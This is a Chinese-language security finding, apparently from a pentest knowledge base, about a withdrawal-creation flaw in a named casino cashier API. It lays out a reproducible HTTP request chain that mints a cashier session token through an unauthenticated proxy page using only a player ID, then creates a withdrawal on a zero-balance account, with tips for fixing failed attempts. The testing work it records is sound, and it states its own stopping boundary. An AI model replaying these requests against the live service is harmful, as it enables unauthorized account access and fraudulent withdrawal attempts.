# capi.cashivio.com 提现 create_transaction：余额校验异步后置（零余额可建单）

业务逻辑缺陷（business-logic）。创建提现单时**不校验余额、不冻结**，余额门禁由后端异步任务后置执行：
建单请求同步返回 code=100「A transaction has been created.」，约 4 秒后该单被自动标记
`manualStatus=Rejected`。=> 提现发起与余额校验非原子，存在重复挂单 / 并发超额发起的风险面，
但单笔不会因此产生资金下发。

## 前置条件

1. 目标白标站点有 RTG/TAGX 收银台，且 `TAGProxy.aspx` 未鉴权（仅凭 RTG_PID 即可铸 cashier 会话 JWT，
   详见同库条目 `rtg-tagproxy-unauth-rtg-pid-cashier-jwt-mint`）。
2. 目标账号（本例 `customer_account_id=63421`）余额约 0 —— 用于证明「零余额也能建单」。
   该栈没有独立余额查询接口，余额只能从 deposit/withdrawal 历史间接判断。
3. 出款通道参数已知（本例：transactionTypeId=2 / methodId=16 / optionId=31 / brandId=2 /
   modalTypeId=2 / formAssignmentId=2 / formTypeId=3，E-Currency，min 20 / max 2000 USD）。

## 链路（照着发即可复现）

### 步 1｜TAGProxy → cashier JWT（无需任何凭据）

```http
GET https://<TAGX_HOST>/mccoreonb/Mobile.WebSite/TAGProxy.aspx?RTG_PID=<PID>&CasinoID=1&SkinID=1&HashedPassword=13E4FF00&Lang=EN&Action=payout
```
先取回显里的 `__VIEWSTATE` / `__EVENTVALIDATION`，再表单 POST 同 URL。
判据：`302`，`Location: https://cashier.cashivio.com/cashier/<JWT>`；
JWT payload 形如 `{"identity":{"event_id":...,","customer_account_id":<账号>},"sub":"access"}`。

### 步 2｜换成 capi accessToken

```http
PUT https://capi.cashivio.com/api/update_session
Authorization: Bearer <cashier JWT>
Content-Type: application/json

{"frontendInfo":{"windowLocation":"https://cashier.cashivio.com/cashier/<JWT>/circles/withdrawals"}}
```
判据：`200 {"data":{"accessToken":"eyJ..."}}`（约 479 字符，**exp 10 分钟**；过期重跑本步）。

### 步 3｜取提现 formToken

```http
GET https://capi.cashivio.com/api/form_assigment?transactionTypeId=2&methodId=16&optionId=31&brandId=2&modalTypeId=2&isActive=true&cashierDisplayMode=circles&language=en&formAssignmentId=2&formTypeId=3
Authorization: Bearer <accessToken>
```
判据：`200`，`data[0].formToken` 存在，且 `form_assignment_id=2 / transaction_type_id=2 /
method_id=16 / option_id=31`。

### 步 4｜对照组：金额下限被同步校验（证明字段名/formToken 全被接受）

```http
POST https://capi.cashivio.com/api/create_transaction
Authorization: Bearer <accessToken>
Content-Type: application/json

{"transaction":{"transactionType":"withdrawal","methodOption":"e-currency","amount":1,"currency":"USD",
 "cryptoCurrency":"LTC","cryptoNetwork":3,"Fee":"","address":"<LTC地址>",
 "methodInfo":{"cryptoCurrency":"LTC","cryptoNetwork":3,"address":"<LTC地址>","Fee":"","feeLogicType":false},
 "formToken":"<上一步的formToken>","windowLocation":"<wl>"}}
```
判据：`200 {"data":null,"message":{"code":101,"description":"The amount 1.00 USD is below the minimum allowed of 20.00 USD."}}`
→ 说明业务层确实解析了 transaction 对象并执行了区间校验，只是**没有余额校验**。

### 步 5｜核心：零余额账号按最低额建单

同步 4 的请求，仅把 `amount` 改为 `20`（其余字段/头部不变）：

```json
{"transaction":{"transactionType":"withdrawal","methodOption":"e-currency","amount":20,"currency":"USD",
 "cryptoCurrency":"LTC","cryptoNetwork":3,"Fee":"","address":"<LTC地址>",
 "methodInfo":{"cryptoCurrency":"LTC","cryptoNetwork":3,"address":"<LTC地址>","Fee":"","feeLogicType":false},
 "formToken":"<fresh formToken>","windowLocation":"<wl>"}}
```
判据（成立）：`200 {"data":{"transactionId":"110490","transactionToken":"eyJ..."},
"message":{"code":100,"description":"A transaction has been created."}}`（响应头 `Server: uvicorn`）。

### 步 6｜只读回查：确认被后端异步否决

```http
GET https://capi.cashivio.com/api/withdrawal_history?isPending=false&cashierDisplayMode=circles&language=en&brandId=2
Authorization: Bearer <accessToken>
```
判据（本例）：`totalRecords=1`，`rows[0] = {"amount":"20.00","createdDate":"2026-11-10T21:12:13.746925",
"currency":"USD","manualStatus":"Rejected","method":"Crypto","option":"Crypto","transactionId":110490}`；
`isPending=true` 为 0 条。建单到 Rejected 约 4 秒。

## 判据小结

| 观察 | 结论 |
|---|---|
| amount=1 → code101 最低额 | 请求契约正确，业务层已解析 |
| amount=20（余额≈0）→ 200 + code100 + transactionId | **创建阶段无余额校验/冻结** |
| 4s 后 history.manualStatus=Rejected | 余额门禁为后置异步校验，与创建非原子 |
| isPending=true 为空 | 该单未进入人工审批队列，无资金下发 |

## 失败时的常见原因

- `422 {"loc":["body","transaction"],"msg":"Field required"}` → **漏发 `Content-Type: application/json`**
  （FastAPI 未按 JSON 解析 body，不是接口拒绝）。
- `401/403` → accessToken 过期（10 分钟）或 update_session 的 `windowLocation` 与当前 cashier 路径不一致，重跑步 2。
- `code 101` 但文案不是最低额（如 insufficient balance）→ 该环境创建阶段**有**余额校验，
  本缺陷不成立（这就是证伪条件）。
- `code` 指向 formToken 无效 → formToken 与 update_session 的会话/通道绑定，必须重取，不能跨会话复用。
- 建单成功但 history 里查不到 → 用了另一个 accessToken/账号，或查询参数 `isPending=false` 写错。

## 边界（复用时务必停手的位置）

本轮按意图停手：**未做提现确认/审批/撤销，未做并发批量建单，未发生任何资金下发**。
若继续验证风险面（重复挂单/并发超额），必须另立授权范围，并注意：
① 订单会被后端自动 Rejected，堆积在订单表/风控队列；
② 该接口没有幂等键，同一 formToken 的复用行为未验证；
③ "建单 200" 不等于出金，判定资金面必须看审批/通道落地状态，不能只看 code=100。
